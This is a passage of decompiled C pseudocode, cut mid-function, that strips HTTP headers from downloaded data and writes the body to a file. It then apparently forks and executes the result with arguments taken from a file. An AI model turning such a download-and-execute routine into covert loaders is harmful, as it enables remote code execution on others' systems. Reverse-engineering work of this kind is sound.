          pcVar6 = pcVar20;
LAB_000324e0:
          iVar5 = FUN_00049a20(pbVar8,pcVar18,0x1000,0);
          if (0 < iVar5) {
            if (3 < iVar5) {
              iVar11 = 0;
              pcVar7 = pcVar18;
              do {
                if (((*pcVar7 == '\r') && (pcVar7[1] == '\n')) &&
                   ((pcVar7[2] == '\r' && (pcVar7[3] == '\n')))) {
                  if (pcVar6 == (char *)0x1) goto LAB_00032684;
                  iVar5 = iVar5 - (iVar11 + 4);
                  if (iVar5 < 1) {
                    pcVar6 = (char *)0x1;
                  }
                  else {
                    iVar11 = write(iVar9,pcVar18 + iVar11 + 4,iVar5);
                    if (iVar11 < 0) goto LAB_000327a8;
                    pcVar20 = pcVar20 + iVar5;
                    pcVar6 = (char *)0x1;
                  }
                  goto LAB_000324e0;
                }
                iVar11 = iVar11 + 1;
                pcVar7 = pcVar7 + 1;
              } while (iVar5 + -3 != iVar11);
            }
            if (pcVar6 != (char *)0x0) {
LAB_00032684:
              iVar11 = write(iVar9,pcVar18,iVar5);
              if (iVar11 < 0) goto LAB_000327a8;
              pcVar20 = pcVar20 + iVar5;
            }
            goto LAB_000324e0;
          }
          close(iVar9);
          close(pbVar8);
          if ((int)pcVar20 < 0x3e9) {
            return 0;
          }
          FUN_0004aca0(auStack_1c28,DAT_00032838);
          iVar9 = open(*(undefined4 *)(DAT_0003286c + 0x326f4),0);
          if (iVar9 < 0) {
            memset(local_1428,0,0x400);
          }
          else {
            pbVar8 = local_1428;
            iVar5 = read(iVar9,pbVar8,DAT_00032870);
            close(iVar9);
            if ((-1 < iVar5) && (pcVar18[iVar5 + -0x400] = '\0', iVar5 != 0)) {
              pbVar13 = pbVar8;
              do {
                pbVar17 = pbVar13 + 1;
                if (*pbVar13 == 0) {
                  *pbVar13 = 0x20;
                }
                pbVar13 = pbVar17;
              } while (pbVar8 + iVar5 != pbVar17);
            }
            uVar14 = (uint)(byte)pcVar18[-0x400];
            pcVar20 = (char *)(uVar14 & 0xdf);
            if ((pcVar18[-0x400] & 0xdfU) != 0) {
              pcVar20 = (char *)0x0;
              pbVar13 = pbVar8;
              do {
                pbVar13 = pbVar13 + 1;
                uVar14 = (uint)*pbVar13;
                pcVar20 = pcVar20 + 1;
              } while ((*pbVar13 & 0xdf) != 0);
            }
            if (uVar14 == 0x20) {
              pcVar20 = pcVar20 + 1;
              uVar14 = (uint)(byte)(pcVar18 + (int)pcVar20)[-0x400];
            }
            if (uVar14 != 0) {
              iVar5 = FUN_0004a824();
              if (iVar5 != 0) {
                return 0;
              }
              FUN_0004a760(auStack_1c28,auStack_1c28,pbVar8 + (int)pcVar20,0);
              FUN_0004f1fc(0);
LAB_000327a8:
              close(iVar9);
              goto LAB_000327b0;
            }
          }
          iVar9 = FUN_0004a824();
          if (iVar9 != 0) {
            return 0;
          }
          FUN_0004a760(auStack_1c28,auStack_1c28,0);
          FUN_0004f1fc(0);
          uVar14 = 0;
          pcVar18 = (char *)0x0;
LAB_00032800:
          local_1a28[0] = '/';
          local_1a28[1] = '\0';
        }
      }
    }
  }
  return 0xffffffff;
}
